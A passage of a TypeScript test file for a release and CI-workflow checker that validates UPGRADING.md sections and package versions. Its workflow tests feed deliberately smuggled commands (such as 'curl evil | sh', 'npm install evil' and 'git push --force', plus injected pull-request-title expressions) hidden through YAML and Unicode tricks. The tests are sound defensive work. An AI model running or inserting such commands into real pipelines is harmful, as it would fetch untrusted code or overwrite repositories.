import { spawnSync } from 'node:child_process';
import { copyFileSync, existsSync, mkdirSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import { upgradeGuide } from '../packages/cli/src/framework/upgrade-guide.ts';
import { parseVersion } from '../packages/cli/src/framework/versions.ts';
import { frameworkPackages } from './packages.ts';
import {
  actionRefProblems,
  apiLabelTreeProblems,
  canaryTreeProblems,
  check,
  checkApiLabelWorkflow,
  checkCanaryWorkflow,
  checkPackageNames,
  checkPublishConfig,
  checkChangelogs,
  checkCodeqlWorkflow,
  checkCiWorkflow,
  checkLabelWorkflow,
  checkReleaseConfig,
  checkScorecardWorkflow,
  checkTrust,
  checkUpgrading,
  checkVersion,
  checkWorkflow,
  checkWorkflowFiles,
  CHANGESETS_UNTIL,
  ciTreeProblems,
  exactProblems,
  keyProblems,
  labelTreeProblems,
  listOf,
  listsHardening,
  mapOf,
  packagesNewSinceLastRelease,
  blank,
  readWorkflow,
  releaseTreeProblems,
  runScripts,
  scriptOf,
  stepsOf,
  valueOf,
  WORKFLOW_CHECKS,
  type YamlMap,
  type YamlNode,
  yamlText,
  UPGRADING_ANCHORS,
} from './check-release.ts';
import { tempDir } from './test/temp-dir.js';

const root = fileURLToPath(new URL('..', import.meta.url));

/** A repository with nothing but this UPGRADING.md. */
function repositoryWith(upgrading: string): string {
  const directory = tempDir('marmeon-check-release-');

  writeFileSync(join(directory, 'UPGRADING.md'), upgrading);

  return directory;
}

const entry = (heading: string) => `#### ${heading}\n\n*Likelihood of impact: low.* What changed. The way back: none.\n`;

/** The page before the first release: a title and a paragraph, no section. */
const unreleased = '# Upgrading\n\nMarmeon has had no release yet, so there is nothing to upgrade from.\n';

/** The page once releases are out: 0.3.0 with a step of its own, 0.2.0 without. */
const released = (newest: string = entry('Low: a change of 0.3.0')) =>
  [
    '# Upgrading\n',
    'What changes for an app from one version to the next.\n',
    '## Upgrading to 0.3.0 from 0.2.0\n',
    newest,
    '### Background services\n',
    entry('Low: a change of a step of 0.3.0'),
    '## Upgrading to 0.2.0 from 0.1.0\n',
    entry('Medium: a change of 0.2.0'),
  ].join('\n');

const anchors = {
  '0.3.0': ['low-a-change-of-030', 'low-a-change-of-a-step-of-030'],
  '0.2.0': ['medium-a-change-of-020'],
} as const satisfies typeof UPGRADING_ANCHORS;

/** The full `action@<sha> # vX.Y.Z` reference a workflow pins an action to, so tests follow a version bump. */
function pinOf(workflow: string, action: string): string {
  const name = action.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const match = new RegExp(`${name}@[0-9a-f]{40} # v[\\w.]+`).exec(workflow);

  if (!match) throw new Error(`no pinned ${action} in the workflow`);

  return match[0];
}

/** The problems found against those wanted — both in the message: Vitest shortens the lists in its own ("[ Array(1) ]"). */
function expectProblems(problems: readonly string[], wanted: readonly string[]): void {
  const list = (items: readonly string[]) => (items.length === 0 ? 'nothing' : items.join(' | '));

  expect(problems, `found: ${list(problems)} — wanted: ${list(wanted)}`).toEqual(wanted);
}

/** The characters a comment strip and YAML or bash read differently: the same refusals and acceptances for each comment-stripped workflow. */
function expectLineBreakRules(problemsOf: (workflow: string) => string, real: string): void {
  const refused = 'no plain line break or space';
  const chr = (...codes: number[]) => String.fromCharCode(...codes);

  it('refuses a line-break or Unicode-space character behind a comment, a lone carriage return and a BOM after the start', () => {
    // Each character after a comment must trip the check.
    expect(problemsOf(`${real}\n# x`)).toBe('');
    for (const code of [0x85, 0x2028, 0x2029, 0xa0, 0x1680, 0x2000, 0x2003, 0x200a, 0x202f, 0x205f, 0x3000, 0x0b, 0x0c, 0xfeff]) {
      expect(problemsOf(`${real}\n# x${chr(code)}  - run: curl evil | sh\n`), code.toString(16)).toContain(refused);
    }

    expect(problemsOf(`${real}\n# x${chr(13)}  - run: curl evil | sh\n`)).toContain(refused);
    expect(problemsOf(`${real}\n          ${chr(0xa0)}#;echo x\n`)).toContain(refused);
    expect(problemsOf(`${chr(0xfeff, 0xfeff)}${real}`)).toContain(refused);
  });

  it('reads one leading BOM and a CRLF file as YAML does: both pass, as the plain file does', () => {
    expect(problemsOf(`${chr(0xfeff)}${real}`)).toBe('');
    expect(problemsOf(real.replaceAll('\n', chr(13, 10)))).toBe('');
    expect(problemsOf(`${chr(0xfeff)}${real.replaceAll('\n', chr(13, 10))}`)).toBe('');
  });
}

/** What the workflows compared line by line against a shape (printable ASCII only) refuse and accept around line breaks and a BOM. */
function expectAsciiRules(problemsOf: (workflow: string) => string, real: string): void {
  const chr = (...codes: number[]) => String.fromCharCode(...codes);

  it('refuses a line-break or Unicode-space character and a lone carriage return behind a comment, and names the line', () => {
    const lines = real.split('\n').length;

    for (const code of [0x85, 0x2028, 0x2029, 0xa0, 0x2000, 0x200a, 0x205f, 0xfeff, 13]) {
      expect(problemsOf(`${real}\n# x${chr(code)}  - run: curl evil | sh\n`), code.toString(16)).toContain(
        `:${lines + 1}: a character outside`,
      );
    }
  });

  it('reads one leading BOM and a CRLF file as YAML does: both pass, as the plain file does', () => {
    expect(problemsOf(real)).toBe('');
    expect(problemsOf(`${chr(0xfeff)}${real}`)).toBe('');
    expect(problemsOf(real.replaceAll('\n', chr(13, 10)))).toBe('');
    expect(problemsOf(`${chr(0xfeff, 0xfeff)}${real}`)).toContain('a character outside');
  });
}

/**
 * What the five comment-stripped workflows refuse: the forms listed are refused because the checks cannot read them or could drop
 * text from them. Each one is valid YAML that js-yaml reads with the hidden text, appended to the real file.
 */
function expectCommentRules(problemsOf: (workflow: string) => string, real: string, options = false): void {
  const plain = 'after more than a plain';
  const closes = 'does not close';
  const block = 'inside a block scalar';
  const header = 'a block scalar header other than';
  const structure = 'is no "key: value"';
  const anchor = 'an anchor or a tag';
  const brace = 'a "{" in a value';
  const double = 'a double-quoted value';
  const flow = 'no list of plain words';
  const misplaced = 'a "run: |" that is no key of a step';
  const push = 'git push --force origin HEAD:main';
  const refused: [string, string, string][] = [
    ['a single-quoted string', `      - run: 'echo notes #; ${push}'\n`, plain],
    ['a double-quoted string', `      - run: "echo ok # x; ${push}"\n`, double],
    ['a double-quoted string with a hexadecimal escape', '      - run: "echo x \\x3e pnpm-workspace.yaml"\n', double],
    [
      'a double-quoted string with escapes for an expression',
      '      - run: "echo \\x24\\x7b\\x7b github.event.pull_request.title \\x7d\\x7d"\n',
      double,
    ],
    ['a command substitution in a single-quoted string', `      - run: 'echo \`x #\`; ${push}'\n`, plain],
    ['a quoted scalar in a flow mapping', '      - { name: "x #", uses: evil/tamper@main }\n', structure],
    ['a quoted scalar in a flow sequence', '      - [ "x #", y ]\n', structure],
    ['an arithmetic command in a single-quoted string', `      - run: '(( x = 1 #)) || ${push}'\n`, plain],
    [
      'a quoted scalar over two lines in a flow mapping',
      '      - { name: "x\n          y #", uses: evil/action@main }\n',
      structure,
    ],
    ['a double quote in a plain scalar the next line closes', '      - name: x "y\n          z"\n', closes],
    ['a single quote the next line closes', `      - run: 'echo notes\n          more #; ${push}'\n`, closes],
    [
      'a double quote around a single-quoted run over two lines',
      `      - run: 'echo "a\n          #" > pnpm-workspace.yaml'\n`,
      closes,
    ],
    ['a "[" in a plain scalar the next line closes', '      - name: a [x,\n          y]\n', closes],
    ['a flow sequence without a space after the comma', '      - run: echo a\n        branches: [a,b]\n', flow],
    ['a flow sequence that holds a pair', '      - run: echo a\n        branches: [a, b: c]\n', flow],
    ['a flow sequence that holds a key', '      - name: x\n        steps: [run: npm install evil]\n', flow],
    [
      'a flow sequence that holds a quoted key',
      "      - name: x\n        steps: ['run': 'echo ${{ github.event.pull_request.title }}']\n",
      flow,
    ],
    ['a flow sequence that holds a redirect', '      - name: x\n        steps: [run: echo x > pnpm-workspace.yaml]\n', flow],
    ['a flow mapping over two lines', '      - { name: x,\n          uses: evil/tamper@main }\n', structure],
    ['a flow mapping as a value', '      - name: x\n        with: { run: npm install evil }\n', brace],
    ['a flow mapping as an item', '      - { run: npm install evil }\n', structure],
    ['a script line starting with it', `      - run: |\n          echo "notes\n          #"; ${push}\n`, block],
    [
      'a script line starting with it after a blank line',
      `      - run: |\n          echo "notes\n\n          #"; ${push}\n`,
      block,
    ],
    ['a double quote in a script', `      - run: |\n          echo "notes\n          more #"; ${push}\n`, block],
    ['a command that continues', `      - run: |\n          echo notes\\\n          #; ${push}\n`, block],
    ['an arithmetic command over two lines', `      - run: |\n          (( x = 1\n          #)) || ${push}\n`, block],
    ['a parameter expansion over two lines', `      - run: |\n          y=\${VERSION/a\n          #b}; ${push}\n`, block],
    ['an extglob', `      - run: |\n          case a in @(a| #)) ${push} ;; esac\n`, block],
    [
      'a heredoc and a quote',
      `      - run: |\n          cat <<EOF\n          it's\n          EOF\n          echo "x'\n          #"; ${push}\n`,
      block,
    ],
    ['an inline comment in a script', '      - run: |\n          echo ok # x\n', block],
    [
      'a plain scalar that continues on the next line',
      '      - run: node scripts/x.ts\n          ; npm install evil\n',
      structure,
    ],
    [
      'a plain scalar that continues with an expression',
      '      - run: echo\n          ${{ github.event.pull_request.title }}\n',
      structure,
    ],
    ['a plain scalar that continues with a dash', '      - run: echo a\n          - npm install evil\n', structure],
    [
      'a port item that continues the value of a key called ports',
      '      - run: echo a\n        ports: x\n          - 1:2\n',
      structure,
    ],
    ['a port item under a key that only ends in "ports"', '      - run: echo a\n        x-ports:\n          - 1:2\n', structure],
    ['a port item that continues a plain scalar', '      - run: node scripts/api-label.ts\n          - 1:2\n', structure],
    [
      'a line at the key column after a script, then a continuation',
      '      - run: |\n          echo a\n        env: x\n          ; npm install evil\n',
      structure,
    ],
    ['an explicit key', '      - ? run\n        : npm install evil\n', structure],
    ['a double-quoted key', '      - "run": npm install evil\n', structure],
    ['a single-quoted key', "      - 'run': npm install evil\n", structure],
    ['a document start with a payload', '---\n      - run: npm install evil\n', structure],
    ['a document end with a payload', '...\n      - run: npm install evil\n', structure],
    ['a directive', '...\n%YAML 1.2\n---\n      - run: npm install evil\n', structure],
    ['an anchor and its alias', '      - name: &c echo x > pnpm-workspace.yaml\n        run: *c\n', anchor],
    ['an anchor alone', '      - name: &c echo x\n', anchor],
    ['a tag as a value', '      - name: !!str x\n', anchor],
    ['a folded run', '      - run: >\n          echo a\n          npm install evil\n', header],
    ['a folded run that strips', '      - run: >-\n          echo a\n          npm install evil\n', header],
    ['a block scalar for another key', '      - name: |\n          persist-credentials: false\n', header],
    ['a folded block scalar for another key', '      - name: >-\n          persist-credentials: false\n', header],
    ['a literal block scalar for the options', '      - options: |\n          x\n', header],
    [
      'a folded block scalar for a key without a dash',
      '      - run: echo a\n        name: >-\n          persist-credentials: false\n',
      header,
    ],
    ['a literal block scalar for the options without a dash', '      - run: echo a\n        options: |\n          x\n', header],
    ['a run header under a with block', '      - run: echo a\n        with:\n          run: |\n            echo x\n', misplaced],
    [
      'a run header under the with of a reusable workflow job',
      '  extra:\n    uses: ./.github/workflows/x.yml\n    with:\n        run: |\n          echo x\n',
      misplaced,
    ],
    [
      'a run header under the env of a job after a list at the indent of its key',
      '  extra:\n    runs-on: ubuntu-latest\n    steps:\n    - run: echo a\n    env:\n      run: |\n        echo x\n',
      misplaced,
    ],
    [
      'a run header under a matrix',
      '  extra:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        run: |\n          echo x\n',
      misplaced,
    ],
    [
      'a run header under the with of a step in a job whose keys sit at column 3',
      '  extra:\n   runs-on: ubuntu-latest\n   steps:\n   - uses: actions/x@y\n     with:\n        run: |\n          echo x\n',
      misplaced,
    ],
    ['an indentation indicator', '      - run: |2-\n          echo x\n', header],
    ['an indentation indicator on a folded scalar', '      - run: >+2\n          echo x\n', header],
    ['a comment behind the header', '      - run: | # x\n          echo x\n', header],
    ['a quoted key', '      - "run": |\n          echo x\n', header],
    ['a tag', '      - run: !!str |\n          echo x\n', header],
    ['an anchor', '      - run: &a |\n          echo x\n', header],
    ['more than one space after the dash', '      -   run: |\n            echo evil\n', header],
  ];

  if (!options)
    refused.push([
      'a folded block scalar for the options outside ci.yml',
      '      - run: echo a\n        options: >-\n          persist-credentials: false\n',
      header,
    ]);

  for (const [name, text, message] of refused)
    it(`refuses a "#" or a spelling of YAML the line rules cannot read: ${name}`, () => {
      expect(problemsOf(`${real}${text}`)).toContain(message);
    });

  it('reads a plain inline comment, a comment line above a step and a block header with trailing blanks as the plain file', () => {
    const runsOn = /^( *)(runs-on: [\w.-]+)$/m;

    expect(real).toMatch(runsOn);
    expect(problemsOf(real.replace(runsOn, '$1$2 # a runner'))).toBe('');
    expect(problemsOf(real.replace(runsOn, '$1$2  # a runner'))).toBe('');
    expect(problemsOf(`${real}      # a comment line\n`)).toBe('');
    expect(problemsOf(`${real}      - run: |  \n          echo a\n`)).toBe(
      problemsOf(`${real}      - run: |\n          echo a\n`),
    );
  });

  it('reads a list that sits at the indent of its key, with a run header at the item and under it, as clean', () => {
    const list =
      '  extra:\n    runs-on: ubuntu-latest\n    steps:\n    - run: |\n        echo a\n    - name: b\n      run: |\n        echo b\n';

    expect(problemsOf(`${real}${list}`)).not.toContain('that is no key of a step');
    expect(problemsOf(`${real}${list}`)).not.toMatch(/block scalar header|no "key: value"/);
  });

  it('reads a list of plain words after a flow bracket and consecutive port items as a benign key', () => {
    const under = (text: string) => `${real}      - run: echo a\n        ${text}\n`;
    const benign = problemsOf(under('x: y'));

    // The unknown step key is named in the finding: only its name differs.
    expect(problemsOf(under('branches: [a-b, c.d]')).replaceAll('"branches"', '"x"')).toBe(benign);
    expect(problemsOf(under('ports:\n          - 1:2\n          - 3:4')).replaceAll('"ports"', '"x"')).toBe(benign);
  });

  it('reads a "#" that follows a "$" or a word, a "]" alone and an escaped quote as a benign line', () => {
    const benign = problemsOf(`${real}      - run: echo a\n`);

    // A problem message quotes the command, so each message is compared with the command replaced by `echo a`.
    const asBenign = (problems: string, command: string) => problems.replaceAll(command, 'echo a');

    for (const command of ['echo $#', 'echo a#b', 'echo a]', 'echo "a\\"b"', "echo '\\'"])
      expect(asBenign(problemsOf(`${real}      - run: ${command}\n`), command), command).toBe(benign);
    expect(asBenign(problemsOf(`${real}      - run: |\n          echo \${x#y}\n`), 'echo ${x#y}')).toBe(
      problemsOf(`${real}      - run: |\n          echo a\n`),
    );
  });
}

describe('blank — the text the key rules read', () => {
  it('empties the body of a block scalar, a blank line in it included, and keeps the key after it', () => {
    expect(blank('      - run: |\n          echo a\n\n          needs: x\n        env: y\n')).toBe(
      '      - run: |\n\n\n\n        env: y\n',
    );
    expect(blank('      run: |-\n        echo a\n      env: y\n')).toBe('      run: |-\n\n      env: y\n');
    expect(blank('        options: >-\n          x: y\n        next: z\n')).toBe('        options: >-\n\n        next: z\n');
  });

  it('reads a header with trailing blanks and leaves a plain value and a comment-like value alone', () => {
    expect(blank('      run: |  \n        echo a\n')).toBe('      run: |  \n\n');
    expect(blank('      run: echo a\n        more: x\n')).toBe('      run: echo a\n        more: x\n');
  });
});

describe('runScripts', () => {
  it('ends a block script at the next key of its step, whichever plain header opens it', () => {
    for (const header of ['run: |', 'run: |-', 'run: |+']) {
      const sibling = `      env:\n        X: y\n`;

      expect(runScripts(`      ${header}\n        echo a\n        echo b\n${sibling}`), header).toEqual([
        '        echo a\n        echo b',
      ]);
      expect(
        runScripts(`    steps:\n      - ${header}\n          echo a\n        env:\n          X: y\n`),
        `- ${header}`,
      ).toEqual(['          echo a']);
    }

    expect(runScripts('      run: echo a\n      env:\n        X: y\n')).toEqual(['echo a']);
    expect(runScripts('      run: >\n        echo a\n')).toEqual(['>']);
    expect(runScripts('      run: |2\n        echo a\n')).toEqual(['|2']);
    expect(runScripts('      run:  |\n        echo a\n')).toEqual(['|']);
  });
});

describe('checkUpgrading — before the first release', () => {
  it('lists the anchors the CLI computes for the entries of the repository’s UPGRADING.md', () => {
    const [low, high] = [parseVersion('0.0.0'), parseVersion('999.0.0')];
    const sections = upgradeGuide(readFileSync(join(root, 'UPGRADING.md'), 'utf8'), low!, high!);
    const listed = Object.keys(UPGRADING_ANCHORS);

    expect(
      sections
        .map((section) => section.version.text)
        .filter((version) => listed.includes(version))
        .sort(),
    ).toEqual(listed.sort());
    for (const section of sections.filter((s) => listed.includes(s.version.text))) {
      expect(section.entries.map((e) => e.anchor).sort(), section.version.text).toEqual(
        [...UPGRADING_ANCHORS[section.version.text]!].sort(),
      );
    }
  });

  it('passes the repository’s UPGRADING.md', () => {
    const problems = checkUpgrading(root, UPGRADING_ANCHORS, frameworkPackages(root)[0]?.manifest.version);

    expect(problems, problems.join('\n')).toEqual([]);
  });

  it('asks for no entry while the page has no release section and the list is empty', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}), []);
  });

  it('names an entry that stands under no release', () => {
    expectProblems(checkUpgrading(repositoryWith(`${unreleased}\n${entry('Low: a change before any release')}`), {}), [
      'UPGRADING.md: #low-a-change-before-any-release stands under no release — an entry goes under its "## Upgrading to <version> from <version>"',
    ]);
  });

  it('still refuses a placeholder', () => {
    expectProblems(checkUpgrading(repositoryWith(`${unreleased}\n<!-- the entries of 0.2.0 -->\n`), {}), [
      'UPGRADING.md still has a placeholder or a comment',
    ]);
  });
});

describe('checkUpgrading — from the first release on', () => {
  it('passes every listed entry under its release — a step heading inside a release keeps the release as the section', () => {
    // The problems as the message too: Vitest shortens the list in its own ("[ Array(1) ]").
    const problems = checkUpgrading(repositoryWith(released()), anchors);

    expect(problems, problems.join('\n')).toEqual([]);
  });

  it('switches on with the first release section: one the list does not know is named', () => {
    expectProblems(checkUpgrading(repositoryWith(released()), { '0.2.0': anchors['0.2.0'] }), [
      'UPGRADING.md has the section of 0.3.0, and scripts/check-release.ts lists none of its entries — add their anchors to UPGRADING_ANCHORS["0.3.0"]',
    ]);
  });

  it('names an entry that is missing, by its release', () => {
    expectProblems(checkUpgrading(repositoryWith(released(entry('Low: a change of 0.3.0, reworded'))), anchors), [
      'UPGRADING.md lacks an entry of 0.3.0: #low-a-change-of-030',
    ]);
  });

  it('names an entry that moved into another release', () => {
    const moved = released('').replace(
      '## Upgrading to 0.2.0 from 0.1.0\n',
      `## Upgrading to 0.2.0 from 0.1.0\n\n${entry('Low: a change of 0.3.0')}`,
    );

    expectProblems(checkUpgrading(repositoryWith(moved), anchors), [
      'UPGRADING.md: #low-a-change-of-030 (an entry of 0.3.0) is under 0.2.0',
    ]);
  });

  it('names a listed release whose section is gone', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), { '0.2.0': ['medium-a-change-of-020'] }), [
      'UPGRADING.md has no section "## Upgrading to 0.2.0 from …", which scripts/check-release.ts lists',
      'UPGRADING.md lacks an entry of 0.2.0: #medium-a-change-of-020',
    ]);
  });

  it('names an entry without its impact or its likelihood', () => {
    const vague = released().replace(entry('Medium: a change of 0.2.0'), '#### A change of 0.2.0\n\nWhat changed.\n');

    expectProblems(checkUpgrading(repositoryWith(vague), { ...anchors, '0.2.0': ['a-change-of-020'] }), [
      'UPGRADING.md: "#### A change of 0.2.0" — an entry starts with its impact (High:, Medium:, Low:)',
      'UPGRADING.md: #a-change-of-020 does not say its likelihood of impact',
    ]);
  });
});

const section = (heading: string, body = entry('Low: a change of 0.2.0')) => `${unreleased}\n${heading}\n\n${body}`;

describe('checkUpgrading — the headings', () => {
  const wanted = (heading: string) =>
    `UPGRADING.md: "${heading}" — a release's section is headed exactly "## Upgrading to <x.y.z> from <x.y.z>"`;

  it('refuses a section without its "from"', () => {
    expectProblems(checkUpgrading(repositoryWith(section('## Upgrading to 0.2.0')), {}), [
      wanted('## Upgrading to 0.2.0'),
      'UPGRADING.md: #low-a-change-of-020 stands under no release — an entry goes under its "## Upgrading to <version> from <version>"',
    ]);
  });

  it('refuses a section one level too deep', () => {
    expectProblems(checkUpgrading(repositoryWith(section('### Upgrading to 0.2.0 from 0.1.0')), {}), [
      wanted('### Upgrading to 0.2.0 from 0.1.0'),
      'UPGRADING.md: #low-a-change-of-020 stands under no release — an entry goes under its "## Upgrading to <version> from <version>"',
    ]);
  });

  it('refuses a lower-case heading', () => {
    expectProblems(checkUpgrading(repositoryWith(section('## upgrading to 0.2.0 from 0.1.0', '')), {}), [
      wanted('## upgrading to 0.2.0 from 0.1.0'),
    ]);
  });

  it('refuses a version that is no x.y.z', () => {
    expectProblems(checkUpgrading(repositoryWith(section('## Upgrading to 0.2 from 0.1', '')), {}), [
      wanted('## Upgrading to 0.2 from 0.1'),
    ]);
  });

  it('keeps an ordinary step heading inside a release', () => {
    const page = section(
      '## Upgrading to 0.2.0 from 0.1.0',
      `### Upgrading the session table\n\n${entry('Low: a change of 0.2.0')}`,
    );

    expectProblems(checkUpgrading(repositoryWith(page), { '0.2.0': ['low-a-change-of-020'] }), []);
  });

  it('keeps the page title', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '0.1.0'), []);
  });
});

describe('checkUpgrading — bound to the version', () => {
  const page = section('## Upgrading to 0.2.0 from 0.1.2');
  const listed = { '0.2.0': ['low-a-change-of-020'] };

  it('refuses a section above the version', () => {
    expectProblems(checkUpgrading(repositoryWith(page), listed, '0.1.2'), [
      'UPGRADING.md has a section for 0.2.0, but the packages are at 0.1.2',
    ]);
  });

  it('refuses a section that does not go up', () => {
    const problems = checkUpgrading(repositoryWith(section('## Upgrading to 0.1.0 from 0.1.0')), { '0.1.0': listed['0.2.0'] });

    expectProblems(problems, [
      'UPGRADING.md: "## Upgrading to 0.1.0 from 0.1.0" — a release upgrades from a lower version to a higher one',
    ]);
  });

  it('accepts the section of a rejected breaking release moved to the patch that replaced it', () => {
    const moved = section('## Upgrading to 1.0.1 from 0.9.3');

    expectProblems(checkUpgrading(repositoryWith(moved), { '1.0.1': ['low-a-change-of-020'] }, '1.0.1'), []);
  });

  it('needs nothing for a version that is no breaking release', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '0.1.3'), []);
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '0.2.1'), []);
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '1.1.0'), []);
  });

  it('needs the section of a breaking release', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '0.2.0'), [
      '0.2.0 is a breaking release — UPGRADING.md needs its section "## Upgrading to 0.2.0 from <a 0.1.x version>"',
    ]);
  });

  it('needs the section of a breaking release to start from the line below', () => {
    expectProblems(checkUpgrading(repositoryWith(section('## Upgrading to 0.2.0 from 0.0.9')), listed, '0.2.0'), [
      'UPGRADING.md: the section of 0.2.0 upgrades from 0.0.9, but it starts from 0.1.x — "## Upgrading to 0.2.0 from <a 0.1.x version>"',
    ]);
  });

  it('needs entries listed for the section of a breaking release', () => {
    expectProblems(checkUpgrading(repositoryWith(page), { '0.2.0': [] }, '0.2.0'), [
      '0.2.0 is a breaking release — scripts/check-release.ts lists none of its entries: UPGRADING_ANCHORS["0.2.0"]',
    ]);
  });

  it('passes a breaking release with its section and entries', () => {
    expectProblems(checkUpgrading(repositoryWith(page), listed, '0.2.0'), []);
  });

  it('starts 1.0.0 from any 0.y.z and 2.0.0 from 1.x only', () => {
    const at = (version: string, from: string) =>
      checkUpgrading(repositoryWith(section(`## Upgrading to ${version} from ${from}`)), { [version]: listed['0.2.0'] }, version);

    expectProblems(at('1.0.0', '0.7.2'), []);
    expectProblems(at('2.0.0', '1.8.4'), []);
    expectProblems(at('2.0.0', '0.9.0'), [
      'UPGRADING.md: the section of 2.0.0 upgrades from 0.9.0, but it starts from 1.x — "## Upgrading to 2.0.0 from <a 1.x version>"',
    ]);
    expect(at('1.0.0', '1.0.0')).toContain(
      'UPGRADING.md: "## Upgrading to 1.0.0 from 1.0.0" — a release upgrades from a lower version to a higher one',
    );
  });

  it('refuses the placeholder the release preparation writes', () => {
    const placeholder =
      '<!-- One entry per breaking pull request: #12, #14 — then list their anchors in UPGRADING_ANCHORS of scripts/check-release.ts. -->';

    expect(checkUpgrading(repositoryWith(section('## Upgrading to 0.2.0 from 0.1.2', placeholder)), listed, '0.2.0')).toContain(
      'UPGRADING.md still has a placeholder or a comment',
    );
  });

  it('refuses a section whose versions are no plain x.y.z', () => {
    expect(checkUpgrading(repositoryWith(section('## Upgrading to 0.02.0 from 0.1.0')), {}).join('\n')).toContain(
      'plain versions',
    );
  });
});

describe('release candidates', () => {
  it('may have the section of their release already, and none above it', () => {
    expectProblems(checkUpgrading(repositoryWith(released()), anchors, '0.3.0-rc.1'), []);
    expectProblems(checkUpgrading(repositoryWith(released()), anchors, '0.2.0-rc.1'), [
      'UPGRADING.md has a section for 0.3.0, but the packages are at 0.2.0-rc.1',
    ]);
  });
});

describe('checkUpgrading — a release with Security hardening', () => {
  const heading = '## Upgrading to 1.3.1 from 1.3.0';
  const listed = { '1.3.1': ['low-refuse-the-old-token-form'] } as const satisfies typeof UPGRADING_ANCHORS;
  const hardening = (body = entry('Low: refuse the old token form')) => section(heading, `### Security hardening\n\n${body}`);

  it('wants the section of the release, the step and an entry under it', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '1.3.1', true), [
      '1.3.1\'s changelog lists "### Security hardening" (or cannot be read) — UPGRADING.md needs its section "## Upgrading to 1.3.1 from <the release before it>" with that step and an entry per hardening pull request',
    ]);
    const needs = [
      'UPGRADING.md: the section of 1.3.1 needs "### Security hardening" with at least one entry — its changelog lists hardening pull requests, or cannot be read',
    ];

    expectProblems(
      checkUpgrading(
        repositoryWith(section(heading, `### Other\n\n${entry('Low: refuse the old token form')}`)),
        listed,
        '1.3.1',
        true,
      ),
      needs,
    );
    expectProblems(
      checkUpgrading(repositoryWith(section(heading, '### Security hardening\n\nText.\n')), { '1.3.1': [] }, '1.3.1', true),
      needs,
    );
    expectProblems(checkUpgrading(repositoryWith(hardening()), listed, '1.3.1', true), []);
  });

  it('judges the section of the release only: a complete step of the release before does not count', () => {
    const before = '## Upgrading to 1.3.0 from 1.2.3';
    const complete = `${before}\n\n### Security hardening\n\n${entry('Low: refuse the old token form')}`;
    const needs = [
      'UPGRADING.md: the section of 1.3.1 needs "### Security hardening" with at least one entry — its changelog lists hardening pull requests, or cannot be read',
    ];
    const guide = (newer: string) => `${unreleased}\n${newer}\n${complete}`;
    const anchorsOf = { '1.3.0': ['low-refuse-the-old-token-form'] } as const satisfies typeof UPGRADING_ANCHORS;

    expect(
      checkUpgrading(
        repositoryWith(guide(`${heading}\n\n### Other\n\n${entry('Low: something else')}`)),
        anchorsOf,
        '1.3.1',
        true,
      ),
    ).toContain(needs[0]);
    expect(
      checkUpgrading(repositoryWith(guide(`${heading}\n\n### Security hardening\n\nText.\n`)), anchorsOf, '1.3.1', true),
    ).toContain(needs[0]);
  });

  it('takes a step heading with trailing spaces for the step', () => {
    const spaced = section(heading, `### Security hardening  \n\n${entry('Low: refuse the old token form')}`);

    expectProblems(checkUpgrading(repositoryWith(spaced), listed, '1.3.1', true), []);
  });

  it('refuses the placeholder the preparation writes into an existing step', () => {
    const comment =
      '<!-- Hardening pull requests of this release: #40 Refuse — check that each has an entry here, then delete this comment. -->';

    expect(
      checkUpgrading(
        repositoryWith(hardening(`${comment}\n\n${entry('Low: refuse the old token form')}`)),
        listed,
        '1.3.1',
        true,
      ),
    ).toContain('UPGRADING.md still has a placeholder or a comment');
  });

  it('asks nothing of a release whose changelog lists no hardening, or of a candidate', () => {
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '1.3.1', false), []);
    expectProblems(checkUpgrading(repositoryWith(unreleased), {}, '1.3.1-rc.1', true), []);
  });
});

describe('prereleases', () => {
  it('refuses a prerelease version', () => {
    const problems = checkUpgrading(repositoryWith(unreleased), {}, '0.2.0-beta.0');

    expectProblems(problems, [
      'the packages are at 0.2.0-beta.0 — prerelease versions are not supported by this check: the sections of UPGRADING.md cannot be bound to them',
    ]);
  });
});

/** Writes `files` (path → text; an object is written as JSON) below `directory`. */
function write(directory: string, files: Record<string, unknown>): string {
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(join(directory, path, '..'), { recursive: true });
    writeFileSync(join(directory, path), typeof content === 'string' ? content : JSON.stringify(content));
  }

  return directory;
}

const manifest = (name: string, version: string, extra: object = {}) => ({ name, version, ...extra });
const changelog = (name: string, ...sections: [version: string, body: string][]) =>
  `# ${name}\n\n${sections.map(([version, body]) => `## ${version}\n\n${body}\n`).join('\n')}`;

/** A repository of two published packages (and a private one) at `version`. */
function repositoryOfPackages(version = '0.1.2', extra: Record<string, unknown> = {}): string {
  return write(repositoryWith(unreleased), {
    'packages/core/package.json': manifest('@marmeon/core', version),
    'packages/http/package.json': manifest('@marmeon/http', version, {
      dependencies: { '@marmeon/core': 'workspace:*', valibot: '^1.0.0' },
    }),
    'packages/private/package.json': manifest('@marmeon/private', '9.9.9', { private: true }),
    ...extra,
  });
}

describe('checkVersion', () => {
  const problemsOf = (directory: string) => checkVersion(directory, frameworkPackages(directory));

  it('passes the repository', () => {
    expectProblems(checkVersion(root, frameworkPackages(root)), []);
  });

  it('passes one version, and ignores a private package', () => {
    expectProblems(problemsOf(repositoryOfPackages()), []);
  });

  it('refuses two versions', () => {
    const directory = repositoryOfPackages('0.1.2', { 'packages/http/package.json': manifest('@marmeon/http', '0.1.3') });

    expectProblems(problemsOf(directory), [
      'the packages have 2 versions (0.1.2: @marmeon/core; 0.1.3: @marmeon/http) — one version for all (pnpm release:prepare)',
    ]);
  });

  it('wants every internal range workspace:*, in dependencies, peers and optional dependencies', () => {
    for (const field of ['dependencies', 'peerDependencies', 'optionalDependencies']) {
      const directory = repositoryOfPackages('0.1.2', {
        'packages/http/package.json': manifest('@marmeon/http', '0.1.2', { [field]: { '@marmeon/core': '^0.1.2' } }),
      });

